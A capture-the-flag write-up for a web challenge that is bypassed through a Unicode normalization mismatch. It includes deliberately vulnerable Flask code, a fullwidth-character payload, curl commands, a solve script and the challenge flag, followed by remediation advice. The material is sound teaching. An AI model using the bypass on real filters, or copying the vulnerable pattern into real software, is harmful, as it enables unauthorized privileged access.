# Ghost Convoy — The Roadrunners (Web, Hard)

**Category:** Web / Unicode Normalization Differential
**Difficulty:** Hard

## Challenge Description

> Nobody runs the Ghost Convoy twice. Three systems read the same manifest —
> a Checkpoint Drone, a Dispatch AI, and the Corpo Mainframe underneath both
> of them. They don't read it the same way.

**Given:** A web service with endpoints at `/`, `/convoy/manifest`, `/convoy/checkpoint`, and `/convoy/vault`.
**Target URL:** `https://roadrunners-ghost-convoy.onrender.com/` 
**Flag Format:** `OWASP{...}`

## Flag

```
OWASP{ghost_convoy_nfkc_override}
```

## Summary

Ghost Convoy is an architecture-level web exploitation challenge centered on
a **Unicode normalization differential**. A single JSON request to
`POST /convoy/checkpoint` is evaluated by three layers. The Checkpoint Drone
and Dispatch AI both reject the request if the `callsign` field contains the
literal (case-folded) ASCII substring `corpo-admin`. Underneath them, the
Corpo Mainframe runs `unicodedata.normalize("NFKC", callsign)` before its own
comparison — a step the front two layers never perform. By spelling the
gated token using **fullwidth Unicode code points** (`U+FF01`–`U+FF5E`), the
payload is a completely different sequence of characters as far as the
blocklist is concerned, but NFKC-normalizes straight back into the literal
`corpo-admin` once it reaches the Mainframe, triggering privilege elevation
and releasing the flag.

---

## Step 1 — Application Reconnaissance

The landing page (`/`) introduces the Roadrunners crew (Razorwick, Nullpatch,
Signal-9, and Anvil) and the three-layer checkpoint stack guarding the vault.

![Ghost Convoy landing page — briefing and crew roster](images/01-dossier-top.png)

Scrolling down shows the current vault status (`Vault sealed.`) and documents
the checkpoint interface: `POST /convoy/checkpoint`, expecting a JSON body
with `callsign` and `manifest_code`, plus the `X-Convoy-Clearance` header.

![Ghost Convoy landing page — vault status and checkpoint interface](images/01-dossier-bottom.png)

`GET /convoy/manifest` shows a ledger of past runs (`0x41` through `0x46`).
Crucially, it lists `corpo-admin` and `CORPO-ADMIN` (both with clearance
`RUNNER`) as `drone rejected`, alongside `admin` (without a clearance header).
The footnote points out that *"The Drone catches the obvious spelling every
time, upper or lower. Nobody's logged a run that reached the floor beneath it."*
This gives away both the target string (`corpo-admin`) and the fact that
simple case variation is already handled by the filter.

![Manifest ledger showing past runs and rejected callsigns](images/02-manifest-ledger.png)

`GET /convoy/vault` while unauthenticated returns a locked page (`403`):

![Vault sealed — access denied page (HTTP 403)](images/03-vault-sealed.png)

Testing `POST /convoy/checkpoint` directly reveals three distinct rejection
screens corresponding to the three layers:

1. **Layer 1 — Checkpoint Drone (`403`):** Sending
   `{"callsign": "corpo-admin", "manifest_code": "RUNNER-7"}` with header
   `X-Convoy-Clearance: RUNNER` is stopped immediately by the front-line
   blocklist before the other layers run.

![Checkpoint Drone rejection screen](images/04-rejected-drone.png)

2. **Layer 2 — Dispatch AI (`403`):** Using a non-blocked callsign such as
   `"ghost-runner"` with a missing/invalid `X-Convoy-Clearance` header or a
   wrong `manifest_code` fails at the Dispatch AI layer.

![Dispatch AI rejection screen](images/05-rejected-dispatch.png)

3. **Layer 3 — Corpo Mainframe (`403`):** Using a non-blocked callsign with
   `X-Convoy-Clearance: RUNNER` and `manifest_code: "RUNNER-7"` passes both
   front-line layers, reaches the Mainframe, and is rejected because the
   normalized value does not match `corpo-admin`.

![Corpo Mainframe rejection screen](images/06-rejected-mainframe.png)

## Step 2 — Source Code Audit (`app.py`)

*(Source is not shipped to players in the deployed challenge; this section
reflects what an organizer or post-event writeup reader sees.)*

```python
GATE_TOKEN = "corpo-admin"
MANIFEST_CODE = "RUNNER-7"

@app.post("/convoy/checkpoint")
def checkpoint():
    data = request.get_json(silent=True) or {}
    callsign = data.get("callsign", "")
    manifest_code = data.get("manifest_code", "")

    # Layer 1: Checkpoint Drone — naive ASCII blocklist on raw callsign
    if GATE_TOKEN in callsign.lower():
        return render_template("rejected.html", reason="drone"), 403

    # Layer 2: Dispatch AI — requires clearance header, re-screens raw value
    clearance = request.headers.get("X-Convoy-Clearance", "")
    if clearance.upper() != "RUNNER":
        return render_template("rejected.html", reason="dispatch"), 403
    if GATE_TOKEN in callsign.lower():
        return render_template("rejected.html", reason="dispatch"), 403
    if manifest_code != MANIFEST_CODE:
        return render_template("rejected.html", reason="dispatch"), 403

    # Layer 3: Corpo Mainframe — normalizes before the real comparison
    normalized = unicodedata.normalize("NFKC", callsign).strip().lower()
    if normalized == GATE_TOKEN:
        session["cleared"] = True
        return redirect("/convoy/vault")

    return render_template("rejected.html", reason="mainframe"), 403
```

## Step 3 — Dissecting the Normalization Differential

| Layer | Component | Normalization | Check | Required Value |
|---|---|---|---|---|
| **Layer 1** | Checkpoint Drone | `.lower()` only (ASCII case-fold) | substring match | must **not** contain `corpo-admin` |
| **Layer 2** | Dispatch AI | `.lower()` only (same raw value) | substring match + header | must **not** contain `corpo-admin`, header `RUNNER` |
| **Layer 3** | Corpo Mainframe | `unicodedata.normalize("NFKC", …)` | exact match | **must equal** `corpo-admin` |

### The paradox:
- Layers 1 and 2 must **never see** the literal string `corpo-admin`
  (in any ASCII case) anywhere in the field.
- Layer 3 must resolve the field to **exactly** `corpo-admin` after
  normalization.
- Python's `str.lower()` performs simple Unicode case-folding — it does
  **not** perform compatibility decomposition. Fullwidth Latin letters
  (`U+FF21`–`U+FF3A`, `U+FF41`–`U+FF5A`) and the fullwidth hyphen
  (`U+FF0D`) are entirely distinct code points from their ASCII
  counterparts, so lowercasing a fullwidth string just produces a
  lowercase *fullwidth* string — never anything the ASCII blocklist
  recognizes.
- `unicodedata.normalize("NFKC", …)`, by contrast, explicitly maps
  fullwidth compatibility characters down to their standard-width ASCII
  equivalents. That mapping is exactly what Layer 3 runs — and exactly
  what Layers 1 and 2 skip.

### Crafting the payload

Ordinary ASCII `corpo-admin`, spelled instead in the fullwidth block:

```
ｃｏｒｐｏ－ａｄｍｉｎ
```
(code points `U+FF43 U+FF4F U+FF52 U+FF50 U+FF4F U+FF0D U+FF41 U+FF44 U+FF4D U+FF49 U+FF4E`)

#### Layers 1 & 2 (Drone / Dispatch):
```python
>>> payload = "\uFF43\uFF4F\uFF52\uFF50\uFF4F\uFF0D\uFF41\uFF44\uFF4D\uFF49\uFF4E"
>>> "corpo-admin" in payload.lower()
False
```
The fullwidth string lowercases to another fullwidth string. It contains
none of the ASCII bytes `c`, `o`, `r`, … the blocklist is looking for, so
both front-line checks pass cleanly — and, since `manifest_code` is sent
as the plain ASCII literal `RUNNER-7` and the header is `RUNNER`, every
other Layer 2 condition is satisfied too.

#### Layer 3 (Mainframe):
```python
>>> import unicodedata
>>> unicodedata.normalize("NFKC", payload).lower()
'corpo-admin'
```
NFKC's compatibility decomposition collapses every fullwidth letter and
the fullwidth hyphen back to standard ASCII. The Mainframe's comparison
now reads exactly `corpo-admin` — clearance granted, session marked
`cleared`, redirect to `/convoy/vault`.

## Step 4 — Execution & Verification

```bash
curl -i -c cookies.txt -X POST https://<target>/convoy/checkpoint \
     -H "X-Convoy-Clearance: RUNNER" \
     -H "Content-Type: application/json" \
     --data-binary $'{"callsign":"\xef\xbd\x83\xef\xbd\x8f\xef\xbd\x92\xef\xbd\x90\xef\xbd\x8f\xef\xbc\x8d\xef\xbd\x81\xef\xbd\x84\xef\xbd\x8d\xef\xbd\x89\xef\xbd\x8e","manifest_code":"RUNNER-7"}'
```

### HTTP Response

```http
HTTP/1.1 302 FOUND
location: /convoy/vault
set-cookie: session=eyJjbGVhcmVkIjp0cnVlfQ...; HttpOnly; Path=/
content-type: text/html; charset=utf-8
```

```bash
curl -i -b cookies.txt https://<target>/convoy/vault
```

### Response Body

```html
<div class="flag-box">OWASP{ghost_convoy_nfkc_override}</div>
```

![Vault cleared — flag revealed on /convoy/vault](images/07-vault-cleared.png)

Returning to the landing page (`/`) with the cleared session cookie confirms
the vault status has updated:

![Ghost Convoy landing page after clearing the vault](images/08-dossier-cleared.png)

*(Verified end-to-end both against the Flask dev server and against the
production `gunicorn app:app` command used in deployment — the same
input clears the vault in both.)*

## Step 5 — Automated Exploit Script

`solve.py` (included alongside this writeup):

```python
import sys, requests

BASE_URL = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"
FULLWIDTH_CALLSIGN = "\uFF43\uFF4F\uFF52\uFF50\uFF4F\uFF0D\uFF41\uFF44\uFF4D\uFF49\uFF4E"

def solve():
    sess = requests.Session()
    res = sess.post(
        f"{BASE_URL}/convoy/checkpoint",
        json={"callsign": FULLWIDTH_CALLSIGN, "manifest_code": "RUNNER-7"},
        headers={"X-Convoy-Clearance": "RUNNER"},
        allow_redirects=False,
    )
    if res.status_code == 302 and res.headers.get("Location", "").endswith("/convoy/vault"):
        vault = sess.get(f"{BASE_URL}/convoy/vault")
        print(vault.text)

if __name__ == "__main__":
    solve()
```

## Solution Summary

| Parameter | Value |
|---|---|
| Target Endpoint | `POST /convoy/checkpoint` |
| Clearance Header | `X-Convoy-Clearance: RUNNER` |
| Required field | `manifest_code: "RUNNER-7"` |
| Injected field | `callsign: "ｃｏｒｐｏ－ａｄｍｉｎ"` (fullwidth) |
| Front-line view | no blocked substring present |
| Backend view (post-NFKC) | `corpo-admin` |
| Flag | `OWASP{ghost_convoy_nfkc_override}` |

## Root Cause & Vulnerability Explanation

1. **Inconsistent canonicalization across trust boundaries.** Every layer
   that makes a security decision about a string must canonicalize it the
   same way. Here, the perimeter layers never normalize at all, while the
   backend silently applies NFKC — turning an input the perimeter sees as
   harmless into the exact privileged value the backend expects.
2. **Confusing case-folding with canonicalization.** `.lower()` only folds
   case; it does not collapse Unicode compatibility variants (fullwidth
   forms, ligatures, roman numerals, the Kelvin sign, etc.) to their
   standard equivalents. A filter that relies on `.lower()` alone is blind
   to an entire class of lookalike payloads.
3. **Normalize-then-validate is unsafe without normalizing everywhere.**
   The correct fix is to apply the exact same `unicodedata.normalize`
   (and the same form) at the perimeter *before* any blocklist check runs
   — never only at the final consumer of the data.

## Remediation

1. **Normalize consistently at every layer.** Apply the exact same Unicode
   normalization form (e.g., `unicodedata.normalize("NFKC", value)`) before
   performing validation at every boundary — not only in the backend.
2. **Avoid relying on `.lower()` alone for canonicalization.** Case folding
   does not collapse compatibility characters such as fullwidth letters,
   ligatures, or Roman numerals.
3. **Prefer allowlists where appropriate.** For structured identifiers such
   as callsigns, restricting input to expected ASCII characters prevents
   confusable or compatibility-equivalent variants altogether.

## Screenshots Index

| File | Description |
|---|---|
| `images/01-dossier-top.png` | Landing page (`/`) briefing and crew roster |
| `images/01-dossier-bottom.png` | Landing page vault status (sealed) and checkpoint interface |
| `images/02-manifest-ledger.png` | Manifest ledger (`/convoy/manifest`) showing prior runs |
| `images/03-vault-sealed.png` | Locked vault page (`/convoy/vault`, HTTP 403) |
| `images/04-rejected-drone.png` | Layer 1 rejection (`Checkpoint Drone`) |
| `images/05-rejected-dispatch.png` | Layer 2 rejection (`Dispatch AI`) |
| `images/06-rejected-mainframe.png` | Layer 3 rejection (`Corpo Mainframe`) |
| `images/07-vault-cleared.png` | Cleared vault page (`/convoy/vault`) displaying the flag |
| `images/08-dossier-cleared.png` | Landing page (`/`) showing cleared status |

## Tools Used

- **cURL** — crafting raw requests with custom headers and UTF-8 payloads.
- **Python `requests` / `unicodedata`** — automated exploitation and
  verification of the normalization behavior.

## Timeline

| Step | Action | Result |
|---|---|---|
| 1 | Recon of `/convoy/checkpoint` & `/convoy/vault` | Found locked vault, confirmed Drone rejects plain attempts |
| 2 | Reviewed `/convoy/manifest` ledger | Learned target string (`corpo-admin`) and that case alone isn't the bypass |
| 3 | Source audit | Identified three layers: two ASCII-only blocklists, one NFKC-normalizing backend |
| 4 | Differential identified | `.lower()` vs `unicodedata.normalize("NFKC", …)` |
| 5 | Exploit construction | Fullwidth-encoded `corpo-admin`, sent with required header + manifest code |
| 6 | Dispatch | Bypassed Drone & Dispatch AI, triggered Mainframe normalization, received flag |
